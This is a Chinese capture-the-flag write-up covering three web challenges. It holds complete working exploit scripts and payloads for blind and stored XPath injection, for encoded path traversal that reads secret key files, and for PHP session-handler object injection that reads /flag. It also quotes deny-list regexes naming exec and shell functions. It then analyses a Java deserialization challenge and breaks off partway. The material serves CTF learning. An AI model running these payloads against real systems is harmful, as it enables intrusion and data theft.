# 2026年江西省第五届赣网杯网络安全大赛线上赛


# 2026年江西省第五届赣网杯网络安全大赛线上赛

## Web

### receipt

访问 ​`http://111.74.9.131:32903/`​，回来 ​`200`​，​`Server`​ 是 ​`Werkzeug/3.1.9 Python/3.11.18`​。标题「回执验真」，正文写数据在 ​`data/receipts.xml`。

```http
GET / HTTP/1.1
Host: 111.74.9.131:32903

HTTP/1.1 200 OK
Server: Werkzeug/3.1.9 Python/3.11.18
Content-Type: text/html; charset=utf-8
Set-Cookie: sid=4cff901e4dd77a2e; HttpOnly; Path=/; SameSite=Lax
```

查询表单是 ​`POST /search`​，字段 ​`payee`​、​`min`​、​`max`​、​`keyword`​。表里四行：​`R1001`​ 张伟 ​`1280`​，​`R1002`​ 张伟 ​`860`​，​`R1003`​ 李娜 ​`2400`​，​`R1004`​ 王强 ​`150`。导航只有「管理员登录」。

`GET /login`​ 是密码框，页面写仅财务管理员可登录，用来新建回单和对账。​`GET /admin`​ 没有页面，​`302`​ 到 ​`/login`。

`payee=张伟`​ 只剩 ​`R1001`​、​`R1002`​，​`payee`​ 进了查询。​`payee='`​ 仍是 ​`200`，表格空，文案「没有匹配的回单」，没有数据库报错。

`payee=or`​、​`payee=and`​、​`payee=' or`​、​`payee=union select`​、​`payee=|`​ 都是 ​`400`​，正文只有 ​`hacker?`​。单独的 ​`select`​、​`UNION`​、​`1=1`​ 是 ​`200`​ 空表。拦住的是独立的 ​`or`​、​`and`​、​`|`，还有空白。

```http
POST /search HTTP/1.1
Host: 111.74.9.131:32903
Content-Type: application/x-www-form-urlencoded
Content-Length: 8

payee=or

HTTP/1.1 400 BAD REQUEST
Content-Length: 7

hacker?
```

`payee='!='x`​ 没有空格，也没有被拦的单词，四条全部回来。值被放进引号，闭合后变成不等于 ​`'x'`。

再接一个谓词。​`'!='x'][true()]['x`​ 还是四条，​`'!='x'][false()]['x`​ 变成空表。​`true()`​ 和 ​`false()` 可以当开关。

`name(/*)='receipts'`​ 为真。​`count(/receipts/*)=5`​，比页面上多一个节点。​`count(//*)=19`​，​`count(//@*)=8`。

前四个子节点名是 ​`receipt`​。子元素名对得上 ​`payee`​、​`amount`​、​`memo`​。​`/receipts/receipt[1]/@*[1]`​ 名 ​`id`​、值 ​`R1001`​，​`@*[2]`​ 名 ​`public`​、值 ​`1`。

第五个节点名 ​`admin`​，只有一个子节点，名 ​`token`​。​`string(/receipts/admin)`​ 长度 ​`32`​，去掉 ​`0123456789abcdef`​ 后长度是 ​`0`。

按位用 ​`contains`​ 对十六进制二分，读出 ​`408999f80cc674f1f4817a3d7c38b785`​。用它做 ​`password`​，​`POST /login`​ 得到 ​`302`​，​`Location: /admin`。同一串改成大写，回来「密码错误」。

```http
POST /login HTTP/1.1
Host: 111.74.9.131:32903
Content-Type: application/x-www-form-urlencoded
Content-Length: 41

password=408999f80cc674f1f4817a3d7c38b785

HTTP/1.1 302 FOUND
Location: /admin
Set-Cookie: sid=c98b5133074582a4; HttpOnly; Path=/; SameSite=Lax
```

带着 ​`sid=c98b5133074582a4`​ 打开 ​`/admin`​，标题变成「审核台」，链接是 ​`/new`​。​`/new`​ 三个字段 ​`payee`​、​`amount`​、​`memo`​，提交到 ​`POST /new`。

同一会话提交 ​`payee=探测甲&amount=1&memo=abcd`​，​`302`​ 到 ​`/r/R1002`​。不带这个 ​`sid`​ 再请求 ​`/r/R1002`​，​`404`，正文「没有这张回单」。回单挂在当前登录会话上。

`/r/R1002`​ 上面是刚填的收款人、金额、摘要。引用表三条：​`PV-2026-0012`​、​`2026-10-03`​、￥​`1280`​、已核销；​`PV-2026-0015`​、​`2026-10-05`​、￥​`860`​、已核销；​`PV-2026-0021`​、​`2026-10-06`​、￥​`2400`​、待核销。页面写台账在 ​`data/ledger.xml`。

保存是 ​`POST /r/<id>/save`​，字段 ​`voucher`​。核销是 ​`POST /r/<id>/verify`，没有字段。

同一会话再建一张，落到 ​`/r/R1003`​。先保存 ​`PV-2026-0021`​ 再核销，​`pre#out` 只有一行。

```text
凭证 PV-2026-0021 | 2026-10-06 | ￥2400 | 待核销 | 设备采购-李娜
```

`voucher=NOPE`​ 时这一行变成「台账中查无此凭证」。​`voucher=' or '1'='1`​ 一次把三条都吐出来，日期、金额、状态、摘要都在，而且没有 ​`hacker?`​。凭证号也拼进了引号，这条链路放行 ​`|`。

换到 ​`sid=ad15b5fd040a1080`​ 新建的 ​`/r/R1004`​，把凭证号存成 ​`'] | //* | //a['`​，再核销。​`//*` 会把台账里没画在引用表上的文本节点一并取出来。

```http
POST /r/R1004/save HTTP/1.1
Host: 111.74.9.131:32903
Cookie: sid=ad15b5fd040a1080
Content-Type: application/x-www-form-urlencoded

voucher=%27%5D+%7C+%2F%2F%2A+%7C+%2F%2Fa%5B%27
```

```http
POST /r/R1004/verify HTTP/1.1
Host: 111.74.9.131:32903
Cookie: sid=ad15b5fd040a1080
Content-Type: application/x-www-form-urlencoded

```

`200`​ 的 ​`pre#out`​ 在三条台账后面多了一行。用同一口令再登录，新建得到 ​`/r/R1005`，保存同一凭证再核销，还是这四行。

```text
凭证 PV-2026-0012 | 2026-10-03 | ￥1280 | 已核销 | 十月差旅-张伟
凭证 PV-2026-0015 | 2026-10-05 | ￥860 | 已核销 | 市内交通-张伟
凭证 PV-2026-0021 | 2026-10-06 | ￥2400 | 待核销 | 设备采购-李娜
flag{xpath_bl1nd_2_st0red_pr3d}
```

从首页盲注读口令，到登录、建单、保存凭证、核销，放在一个脚本里。

```python
#!/usr/bin/env python3
import http.client
import re
import urllib.parse

HOST, PORT = "111.74.9.131", 32903


def call(method, path, data=None, cookie=None):
    conn = http.client.HTTPConnection(HOST, PORT, timeout=20)
    headers = {}
    body = None
    if cookie:
        headers["Cookie"] = cookie
    if data is not None:
        body = urllib.parse.urlencode(data)
        headers["Content-Type"] = "application/x-www-form-urlencoded"
    conn.request(method, path, body, headers)
    resp = conn.getresponse()
    raw = resp.read().decode("utf-8", "replace")
    return resp.status, resp.getheader("Location"), resp.getheader("Set-Cookie"), raw


def oracle(expr):
    payload = "'!='x'][" + expr + "]['x"
    status, _, _, html = call(
        "POST", "/search", {"payee": payload, "min": "", "max": "", "keyword": ""}
    )
    if status == 400 or "hacker" in html:
        raise RuntimeError("filtered: " + expr)
    return bool(re.search(r"<td>R\d+</td>", html))


def extract_hex(expr, length):
    alphabet = "0123456789abcdef"
    out = []
    for pos in range(1, length + 1):
        pool = alphabet
        while len(pool) > 1:
            mid = len(pool) // 2
            left = pool[:mid]
            hit = oracle("contains('%s',substring(%s,%d,1))" % (left, expr, pos))
            pool = pool[:mid] if hit else pool[mid:]
        out.append(pool)
    return "".join(out)


def main():
    token = extract_hex("string(/receipts/admin/token)", 32)
    status, location, cookie, _ = call("POST", "/login", {"password": token})
    if status != 302 or not cookie:
        raise SystemExit("login failed %s %s" % (status, location))
    sid = cookie.split(";", 1)[0]
    status, location, _, _ = call(
        "POST", "/new", {"payee": "a", "amount": "1", "memo": "t"}, sid
    )
    rid = location.rsplit("/", 1)[-1]
    call("POST", "/r/%s/save" % rid, {"voucher": "'] | //* | //a['"}, sid)
    _, _, _, page = call("POST", "/r/%s/verify" % rid, {}, sid)
    match = re.search(r'<pre id="out">(.*?)</pre>', page, re.S)
    print(match.group(1) if match else page)


if __name__ == "__main__":
    main()
```

flag{xpath_bl1nd_2_st0red_pr3d}

### 封档处

访问入口，回来一个封档处首页，​`Server: Apache/2.4.68 (Debian)`，导航只有公示栏、收件口、核验台三个入口。

```shell
$ curl -sS -i http://111.74.9.131:48803/ | head -8
HTTP/1.1 200 OK
Date: Sat, 31 Oct 2026 03:09:35 GMT
Server: Apache/2.4.68 (Debian)
Vary: Accept-Encoding
Content-Length: 1426
Content-Type: text/html; charset=UTF-8
```

公示栏页面把两个模板文件直接挂出来，​`default.txt`​ 和 ​`handover.txt`。

```shell
$ curl -sS http://111.74.9.131:48803/bulletin/ | grep -o 'render.php?template=[^"]*'
render.php?template=default.txt
render.php?template=handover.txt

$ curl -sS 'http://111.74.9.131:48803/bulletin/render.php?template=default.txt'
2026-09-22 封存公示

本周只收案件附件和移交备忘。
核验台明天启封后，按编号领取回执。
运行环境按九月的镜像冻结，配置不在页面上。

$ curl -sS 'http://111.74.9.131:48803/bulletin/render.php?template=handover.txt'
移交备忘

公示模板在 bulletin/templates。
站点配置挂在 sites-enabled，默认站点已经拆掉。
视图材料在库房 keys 目录，不在页面上。
回执编号按印章规则现算。
```

`handover.txt`​ 把位置说得很清楚：模板在 ​`bulletin/templates`​，站点配置在 ​`sites-enabled`​，材料在 ​`keys`​ 目录，回执号按规则现算。​`render.php?template=.`​ 能列出模板目录，里面只有 ​`default.txt`​ 和 ​`handover.txt`。

```shell
$ curl -sS 'http://111.74.9.131:48803/bulletin/render.php?template=.'
default.txt
handover.txt
```

先试常规穿越，​`template=../../etc/passwd`​ 被挡成 ​`400 材料名无效`​。把 ​`..`​ 换成 URL 编码的 ​`%2e%2e`​，并让 curl 原样发出，不再被客户端归一化，黑名单就看不到字面上的 ​`..`。

```shell
$ curl -sS -i 'http://111.74.9.131:48803/bulletin/render.php?template=../../etc/passwd' | head -3
HTTP/1.1 400 Bad Request
材料名无效

$ curl -sS -g --path-as-is 'http://111.74.9.131:48803/bulletin/render.php?template=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname'
没有这份材料

$ curl -sS -g --path-as-is 'http://111.74.9.131:48803/bulletin/render.php?template=%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fhostname'
717015c721ad
```

五层 ​`../`​ 从 ​`bulletin/templates`​ 回到 ​`/`​，​`/etc/hostname`​ 的内容是 ​`717015c721ad`​。四层时返回 ​`没有这份材料`​，说明目录深度正好是 ​`/var/www/html/bulletin/templates`​。拿到 LFI 后把源码读出来，​`render.php`​ 先对 ​`$_SERVER['QUERY_STRING']`​ 里的 ​`template`​ 做字符白名单和 ​`str_contains($name, '..')`​ 检查，之后才 ​`rawurldecode($name)`​ 拼路径，编码后的 ​`%2e%2e` 就是从这里绕过去的。

```php
$query = (string) ($_SERVER['QUERY_STRING'] ?? '');
if (preg_match('/(?:^|&)template=([^&]*)/', $query, $matched) !== 1) {
    http_response_code(400);
    echo "材料名无效\n";
    exit;
}
$name = $matched[1];
if ($name === '' || strlen($name) > 240 || preg_match('#^[A-Za-z0-9%./_-]+$#', $name) !== 1 || str_contains($name, '..')) {
    http_response_code(400);
    echo "材料名无效\n";
    exit;
}
$decoded = rawurldecode($name);
if (str_contains($decoded, "\0") || preg_match('#flag|passwd|environ|shadow|outbox|sessions|://#i', $decoded) === 1) {
    http_response_code(400);
    echo "材料名无效\n";
    exit;
}
$path = __DIR__ . '/templates/' . $decoded;
```

继续读 ​`lib`​ 和 ​`desk` 下的文件。

```shell
$ up='%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f%2e%2e%2f'
$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}var%2fwww%2fhtml%2fdesk%2ffetch.php"
<?php

$id = (string) ($_GET['id'] ?? '');
if (preg_match('/^[a-f0-9]{12}$/', $id) !== 1) {
    http_response_code(400);
    header('Content-Type: text/plain; charset=utf-8');
    echo "编号无效\n";
    exit;
}

$path = '/var/lib/nightledger/outbox/' . $id . '.txt';
if (!is_file($path)) {
    http_response_code(404);
    header('Content-Type: text/plain; charset=utf-8');
    echo "没有这份回执\n";
    exit;
}

header('Content-Type: text/plain; charset=utf-8');
header('X-Content-Type-Options: nosniff');
readfile($path);
```

`fetch.php`​ 的编号是 12 位十六进制，不是纯数字；之前 ​`202609220001`​ 能过格式校验只是因为它恰好都是十六进制字符。回执文件在 ​`/var/lib/nightledger/outbox/<id>.txt`​，​`outbox`​ 这个目录名在 ​`render.php`​ 的黑名单里，不能直接列目录。回执照样由 ​`Stamp.php` 现算。

```php
class Stamp
{
    private $slip;
    private $caption;

    public function press($body): void
    {
        $slip = is_string($this->slip) ? $this->slip : '';
        if (preg_match('/^[a-z0-9]{8,16}$/', $slip) !== 1) {
            return;
        }
        $key = nightledger_view_key();
        if (strlen($key) !== 32) {
            return;
        }
        $caption = is_string($this->caption) ? $this->caption : '';
        $expect = substr(hash('sha256', $slip . $key), 0, 8);
        if (strlen($caption) !== 8 || !hash_equals($expect, $caption)) {
            return;
        }
        $text = (string) $body;
        if ($text === '') {
            return;
        }
        $id = substr(hash_hmac('sha256', $slip, $key), 0, 12);
        $dir = '/var/lib/nightledger/outbox';
        if (!is_dir($dir) && !@mkdir($dir, 0770, true) && !is_dir($dir)) {
            return;
        }
        @file_put_contents($dir . '/' . $id . '.txt', $text);
    }
}
```

`slip`​ 是 8 到 16 位小写字母数字，​`caption`​ 是 ​`sha256(slip . view_key)`​ 的前 8 个十六进制字符，回执号是 ​`HMAC-SHA256(slip, view_key)`​ 的前 12 位。​`view_key`​ 在 ​`key.php`​ 里由 ​`keys/view.key`​ 的前 32 字节和 ​`keys/generation`​ 拼起来再做一次 ​`sha256`。

```php
function nightledger_view_key(): string
{
    $material = nightledger_material();
    $generation = nightledger_generation();
    if ($material === '' || $generation === '') {
        return '';
    }
    return hash('sha256', $material . $generation, true);
}
```

回执写入由 ​`LedgerRow`​ 的析构函数触发，​`Fragment` 负责读文件。

```php
class LedgerRow
{
    private $stamp;
    private $body;
    private $generation;

    public function __wakeup(): void
    {
        if (!$this->generationMatches()) {
            $this->stamp = null;
        }
    }

    public function __destruct()
    {
        if (!$this->generationMatches()) {
            return;
        }
        if ($this->stamp instanceof Stamp) {
            $this->stamp->press($this->body);
        }
    }

    private function generationMatches(): bool
    {
        $want = nightledger_generation();
        $got = is_string($this->generation) ? $this->generation : '';
        if ($want === '' || strlen($got) !== strlen($want)) {
            return false;
        }
        return hash_equals($want, $got);
    }
}
```

```php
class Fragment
{
    private $src;
    private $mac;

    public function __toString(): string
    {
        if (!is_string($this->src) || !is_string($this->mac)) {
            return '';
        }
        if (strlen($this->src) < 1 || strlen($this->src) > 64) {
            return '';
        }
        $length = strlen($this->src);
        for ($i = 0; $i < $length; $i++) {
            $ord = ord($this->src[$i]);
            if ($ord < 32 || $ord === 127) {
                return '';
            }
        }
        if (str_contains($this->src, '://') || str_contains($this->src, '..')) {
            return '';
        }
        $key = nightledger_view_key();
        if (strlen($key) !== 32 || strlen($this->mac) !== 32) {
            return '';
        }
        $expect = hash_hmac('sha256', $this->src, $key, true);
        if (!hash_equals($expect, $this->mac)) {
            return '';
        }
        $data = @file_get_contents($this->src);
        if (!is_string($data) || $data === '') {
            return '';
        }
        return substr($data, 0, 512);
    }
}
```

`LedgerRow`​ 的 ​`generation`​ 必须等于 ​`keys/generation`​，​`stamp`​ 是 ​`Stamp`​，​`body`​ 交给 ​`Stamp::press`​。​`Fragment`​ 的 ​`src`​ 是文件路径，​`mac`​ 是 ​`HMAC-SHA256(src, view_key)`​ 的原始 32 字节；MAC 对上才会 ​`file_get_contents`​ 并返回前 512 字节。补录口的 ​`unserialize` 只允许数组，不允许对象。

```php
$raw = (string) ($_POST['meta'] ?? '');
if ($raw === '' || strlen($raw) > 2000 || preg_match('/O:|C:|R:|system|exec|passthru|shell_exec|popen|proc_open/i', $raw)) {
    http_response_code(400);
    $notice = '说明被拒绝。这里只收纯文本元数据。';
} else {
    $meta = @unserialize($raw, ['allowed_classes' => false]);
    if (!is_array($meta)) {
        http_response_code(400);
        $notice = '说明不是数组，已丢弃。';
    } else {
        $title = htmlspecialchars((string) ($meta['title'] ?? '未命名'), ENT_QUOTES, 'UTF-8');
        $notice = '已记录说明：' . $title;
    }
}
```

收件口把文件存到 ​`/var/lib/nightledger/uploads/<ticket>`​，​`ticket`​ 是 16 位十六进制；文件名过滤只检查 ​`$file['name']`​，挡 ​`|<>\0`​ 和 ​`O:|C:|<\?`，但不管原始 multipart 文件名里除 basename 之外的部分。

```php
$name = (string) ($file['name'] ?? '');
if ($name === '' || strlen($name) > 120 || strpbrk($name, "|<>\0") !== false || preg_match('/O:|C:|<\?/i', $name)) {
    http_response_code(400);
    echo '文件名不被接受';
    exit;
}
$store = '/var/lib/nightledger/uploads';
$ticket = bin2hex(random_bytes(8));
$dest = $store . '/' . $ticket;
move_uploaded_file($file['tmp_name'], $dest);
```

核验台的 ​`open.php`​ 先 ​`require bootstrap.php`​，再 ​`session_start()`​。这个顺序让 session 里的对象在解码时能拿到 ​`LedgerRow`​、​`Stamp`​、​`Fragment` 的类定义。

```php
require_once __DIR__ . '/../lib/bootstrap.php';
session_start();
```

把 ​`view.key`​ 和 ​`generation` 读出来。

```shell
$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}var%2flib%2fnightledger%2fkeys%2fview.key" | xxd
00000000: ac0c 46a7 96b9 c3e1 01c3 ee70 fc0f c182  ..F........p....
00000010: a708 7e46 f9ac a3ef cf5a fc37 207a 1504  ..~F.....Z.7 z..

$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}var%2flib%2fnightledger%2fkeys%2fgeneration"
20260922
```

`/var/lib/nightledger`​ 下还有 ​`outbox`​、​`sessions`​、​`shift.log`​、​`uploads`​，​`/`​ 下有 ​`flag`​。​`outbox`​ 和 ​`sessions`​ 都在 ​`render.php`​ 的关键词黑名单里，不能直接列目录，只能靠 ​`fetch.php` 按算出的 12 位编号取。

```shell
$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}var%2flib%2fnightledger"
keys
outbox
prefix
sessions
shift.log
uploads

$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}"
.dockerenv
bin
boot
dev
etc
flag
home
lib
lib64
media
mnt
opt
proc
root
run
sbin
srv
sys
tmp
usr
var
```

站点配置在 ​`sites-enabled/night-ledger.conf`，里面直接写出了 session 的差异。

```shell
$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}etc%2fapache2%2fsites-enabled%2fnight-ledger.conf"
<VirtualHost *:80>
    ServerName nightledger
    DocumentRoot /var/www/html

    <Directory /var/www/html/intake>
        php_admin_value session.serialize_handler php_serialize
        php_admin_flag session.use_cookies Off
        php_admin_flag session.use_only_cookies On
        php_admin_flag session.use_strict_mode Off
        php_admin_flag session.upload_progress.enabled On
        php_admin_flag session.upload_progress.cleanup Off
        php_admin_value session.name DUTYSESS
        php_admin_value session.save_path /var/lib/nightledger/sessions
        php_admin_value session.gc_maxlifetime 86400
    </Directory>

    <Directory /var/www/html/desk>
        php_admin_value session.serialize_handler php
        php_admin_flag session.use_cookies On
        php_admin_flag session.use_only_cookies On
        php_admin_flag session.use_strict_mode Off
        php_admin_flag session.upload_progress.enabled Off
        php_admin_flag session.upload_progress.cleanup On
        php_admin_value session.name DUTYSESS
        php_admin_value session.save_path /var/lib/nightledger/sessions
        php_admin_value session.gc_maxlifetime 86400
    </Directory>
</VirtualHost>
```

`/intake`​ 用 ​`php_serialize`​ 写 session，​`/desk`​ 用 ​`php`​ 解码，两个目录共用 ​`/var/lib/nightledger/sessions`​。​`/intake`​ 关了 cookie，session id 只能从 multipart 表单字段 ​`DUTYSESS`​ 来；​`session.upload_progress.enabled`​ 打开、​`cleanup` 关闭，上传的原始文件名会写进 session。这个 handler 不一致就是入口。

先用 ​`ShiftLog`​ 验证注入能不能成立。​`ShiftLog::__destruct`​ 会把 ​`sha256($cmd)`​ 追加到 ​`/var/lib/nightledger/shift.log`，写没写进去一看就知道。

```http
POST /intake/upload.php HTTP/1.1
Host: 111.74.9.131:48803
Content-Type: multipart/form-data; boundary=----oracle2
Cookie: DUTYSESS=abcdefabcdef
Content-Length: 375

------oracle2
Content-Disposition: form-data; name="DUTYSESS"

abcdefabcdef
------oracle2
Content-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"

probe
------oracle2
Content-Disposition: form-data; name="attachment"; filename="x|O:8:\"ShiftLog\":2:{s:3:\"cmd\";s:4:\"TEST\";s:4:\"path\";s:0:\"\";}/f.txt"
Content-Type: text/plain

X
------oracle2--
```

`filename`​ 里的 ​`|`​ 和序列化对象放在目录部分，​`upload.php`​ 只看到 basename ​`f.txt`​，过滤通过。原始文件名写进 session 后，​`/desk`​ 用 ​`php`​ 解码，把 ​`|`​ 后面的 ​`O:8:"ShiftLog"...`​ 当成 session 值反序列化，​`ShiftLog` 对象在请求结束时析构。

```shell
$ curl -sS -g --path-as-is "http://111.74.9.131:48803/bulletin/render.php?template=${up}var%2flib%2fnightledger%2fshift.log"
94ee059335e587e501cc4bf90613e0814f00a7b08bc7c648fd865a2af6a22cc2
```

`shift.log`​ 里出现 ​`sha256("TEST")`​，对象注入成立。下面换成 ​`LedgerRow -> Stamp -> Fragment(/flag)`​。PHP 的私有属性名要写成 ​`\0Class\0prop`​，直接在 multipart 文件名里放 NUL 会被上传过滤挡掉；PHP 的 ​`S:`​ 序列化支持 ​`\00`​ 转义，私有属性名和 32 字节 MAC 都用 ​`S:` 的十六进制转义写成 ASCII，文件名里就不会出现 NUL 或换行。

```text
O:9:"LedgerRow":3:{S:16:"\00LedgerRow\00stamp";O:5:"Stamp":2:{S:11:"\00Stamp\00slip";s:10:"slip000004";S:14:"\00Stamp\00caption";s:8:"2db1e70e";}S:15:"\00LedgerRow\00body";O:8:"Fragment":2:{S:13:"\00Fragment\00src";s:5:"/flag";S:13:"\00Fragment\00mac";S:32:"\ae\7b\28\67\3e\f1\33\dd\04\21\aa\a6\93\58\11\ba\d5\f0\69\9d\76\e0\43\f5\09\dc\44\b5\6e\9c\1e\4d";}S:21:"\00LedgerRow\00generation";s:8:"20260922";}
```

`generation`​ 是 ​`20260922`​，​`slip`​ 是 ​`slip000004`​，​`caption`​ 是 ​`sha256("slip000004" . view_key)`​ 的前 8 位 ​`2db1e70e`​。​`body`​ 是 ​`Fragment`​，​`src=/flag`​，​`mac=HMAC-SHA256("/flag", view_key)`​。​`Stamp::press`​ 把 ​`body`​ 转成字符串时触发 ​`Fragment::__toString`​，读 ​`/flag`​ 并把内容写进 ​`outbox/<id>.txt`​，​`id`​ 是 ​`HMAC-SHA256("slip000004", view_key)`​ 的前 12 位 ​`51d70a5647cd`。

完整脚本从 LFI 读钥匙和 generation，再发上面的 multipart，触发 ​`/desk/open.php`，最后按 id 取回执。

```python
import http.client, hashlib, hmac

HOST, PORT = '111.74.9.131', 48803
UP = '%2e%2e%2f' * 5

def lfi(path):
    conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
    conn.request('GET', '/bulletin/render.php?template=' + UP + path.lstrip('/').replace('/', '%2f'))
    r = conn.getresponse()
    return r.read()

view = lfi('/var/lib/nightledger/keys/view.key')[:32]
generation = lfi('/var/lib/nightledger/keys/generation').strip()
key = hashlib.sha256(view + generation).digest()

src = '/flag'
mac = hmac.new(key, src.encode(), hashlib.sha256).digest()
mac_esc = ''.join('\\%02x' % b for b in mac)
slip = 'slip000004'
caption = hashlib.sha256(slip.encode() + key).hexdigest()[:8]
rid = hmac.new(key, slip.encode(), hashlib.sha256).hexdigest()[:12]

ser = (
    'O:9:"LedgerRow":3:{'
    'S:16:"\\00LedgerRow\\00stamp";O:5:"Stamp":2:{'
    'S:11:"\\00Stamp\\00slip";s:%d:"%s";'
    'S:14:"\\00Stamp\\00caption";s:8:"%s";}'
    'S:15:"\\00LedgerRow\\00body";O:8:"Fragment":2:{'
    'S:13:"\\00Fragment\\00src";s:%d:"%s";'
    'S:13:"\\00Fragment\\00mac";S:32:"%s";}'
    'S:21:"\\00LedgerRow\\00generation";s:8:"%s";}'
) % (len(slip), slip, caption, len(src), src, mac_esc, generation.decode())

sid = 'fabfabfabfab'
filename = ('x|' + ser + '/f.txt').replace('"', '\\"')
boundary = '----final'
body = (
    ('--' + boundary + '\r\nContent-Disposition: form-data; name="DUTYSESS"\r\n\r\n' + sid + '\r\n').encode()
    + ('--' + boundary + '\r\nContent-Disposition: form-data; name="PHP_SESSION_UPLOAD_PROGRESS"\r\n\r\nprobe\r\n').encode()
    + ('--' + boundary + '\r\nContent-Disposition: form-data; name="attachment"; filename="' + filename + '"\r\nContent-Type: text/plain\r\n\r\nX\r\n').encode()
    + ('--' + boundary + '--\r\n').encode()
)
conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
conn.request('POST', '/intake/upload.php', body=body, headers={'Content-Type': 'multipart/form-data; boundary=' + boundary, 'Cookie': 'DUTYSESS=' + sid, 'Content-Length': str(len(body))})
conn.getresponse().read()

conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
conn.request('GET', '/desk/open.php', headers={'Cookie': 'DUTYSESS=' + sid})
conn.getresponse().read()

conn = http.client.HTTPConnection(HOST, PORT, timeout=10)
conn.request('GET', '/desk/fetch.php?id=' + rid)
print(conn.getresponse().read().decode().strip())
```

执行后回执返回 flag。

```text
flag{OxnI8L41O0NMZucls3oogVS9Qx1Jx7sX}
```

flag{OxnI8L41O0NMZucls3oogVS9Qx1Jx7sX}

### 折潮

`zhechao.zip`​ 解压后是 ​`README.txt`​、​`sheets/east.txt`​、​`web/index.html`​ 和 ​`src/ctf/tide/` 下的 16 个 Java 文件。目录里没有构建产物或配置，源码就是全部。

```shell
$ cd /tmp && rm -rf zhechao_src && mkdir zhechao_src && cd zhechao_src && unzip -o ../zhechao.zip >/dev/null && find . -type f -printf '%p %s\n' | sort
./README.txt 206
./sheets/east.txt 46
./src/ctf/tide/Bins.java 1831
./src/ctf/tide/Capsule.java 4824
./src/ctf/tide/Cast.java 929
./src/ctf/tide/Gauge.java 437
./src/ctf/tide/House.java 1685
./src/ctf/tide/Label.java 1208
./src/ctf/tide/LegacyLock.java 167
./src/ctf/tide/Order.java 868
./src/ctf/tide/Plate.java 320
./src/ctf/tide/Probe.java 2255
./src/ctf/tide/Sheet.java 1285
./src/ctf/tide/Slip.java 431
./src/ctf/tide/Station.java 11932
./src/ctf/tide/Ticks.java 305
./src/ctf/tide/TideKey.java 2258
./src/ctf/tide/TideMark.java 1214
./web/index.html 5302
```

README 写明入口是 ​`ctf.tide.Station`​，按 JDK 17 编译；​`sheets/east.txt`​ 只有一行“东矶白日潮位平稳，抄件已挂出。” 站点逻辑集中在 ​`Station`。

访问根路径，返回 200，响应头把站码和 ETag 都带了出来。

```shell
$ curl -s -i --max-time 15 http://111.74.9.131:59199/ | head -60
HTTP/1.1 200 OK
Date: Sat, 31 Oct 2026 02:03:16 GMT
Content-type: text/html; charset=utf-8
Etag: "9c21e74b"
X-station: HT-19C2
Content-length: 5335
X-content-type-options: nosniff
Cache-control: no-store

<!DOCTYPE html>
<html lang="zh-CN">
<head>
...
```

页面正文是一个提交到 ​`/cast`​ 的 textarea 表单，旁边的按钮请求 ​`/sample`​；脚本把输入放进 JSON 的 ​`capsule`​ 字段再 POST 回来，成功后在 ​`#out`​ 里显示 ​`data.line`​。站码是 ​`HT-19C2`，ETag 是 8 位十六进制。

看 ​`Station`​。​`cast`​ 只从请求体里取 ​`capsule`​，去掉空白后限制 20000 字符，然后用 ​`TideKey.night(plate, House.drift())`​ 解封、用 ​`TideKey.aad(plate, TideKey.CAST, House.drift())`​ 做 AAD，最后只接受 ​`Cast`​ 并返回 ​`Cast.line()`。

```java
byte[] drift = House.drift();
Object value = Capsule.open(TideKey.night(plate, drift), TideKey.aad(plate, TideKey.CAST, drift), token);
if (!(value instanceof Cast)) {
    return Answer.bad();
}
String line = ((Cast) value).line();
```

密钥只依赖 plate 和 drift，没有随机数。plate 从 ​`X-station`​ 拿到，drift 的算法在 ​`House`。

`House.install`​ 把发布的 4 字节存进 ​`shown`​，把 ​`fold(plate, shown)`​ 存进 ​`drift`​；​`House.tag()`​ 返回 ​`shown`​ 的十六进制，而 ​`Station.send`​ 把 ​`House.tag()`​ 写进 ​`ETag`。折叠函数逐字节相加再异或，最后交换第 0 和第 2 字节。

```java
byte[] text = plate.getBytes(StandardCharsets.UTF_8);
byte[] out = new byte[4];
for (int i = 0; i < 4; i++) {
    int signed = published[i];
    int letter = text[(i * 3 + 1) % text.length] & 0xff;
    out[i] = (byte) ((signed + letter) ^ (0x5A + i * 17));
}
byte swap = out[0];
out[0] = out[2];
out[2] = swap;
```

所以 ETag 里的 ​`9c21e74b`​ 是 fold 前的 4 字节，plate 是 ​`HT-19C2`，折叠后的 drift 可以直接算，不用碰 AES。夜班密钥和 AAD 也就能复算。

`TideKey.night`​ 用 plate 和 drift 生成 16 字节缓冲，做 8 轮混合，取 SHA-256 前 16 字节，最后把 ​`key[0]`​ 异或 ​`0xC1`​；​`aad`​ 是 plate 字节后面接 ​`0xC1`​、​`0x9B`​ 和 4 字节 drift。​`Label.held`​ 把 drift 按位置异或后查表 ​`qwertyuiopasdfgh`​，​`Label.cue`​ 取 ​`drift[1] ^ 0x06`​ 和 ​`drift[3] ^ 0x2A`​ 的十六进制，​`Label.witness`​ 把四个字节异或后再异或 ​`0x3C`。

`Capsule.open`​ 先 Base64 MIME 解码，要求前两字节是 ​`0x01 0x17`​，取 12 字节 IV，用 AES/GCM/NoPadding 和 128 位 tag 解密，AAD 就是上面的 aad。解密后是 raw deflate，解压上限 16384 字节，再交给 ​`ObjectInputStream`。

过滤器是 ​`maxdepth=16;maxrefs=64;maxbytes=8192;maxarray=4;ctf.tide.*;java.lang.String;!*`​，除了 ​`ctf.tide`​ 和 ​`String` 其它类全部拒绝。常见的 JDK gadget 链走不通，只能从题目自己的类里找。

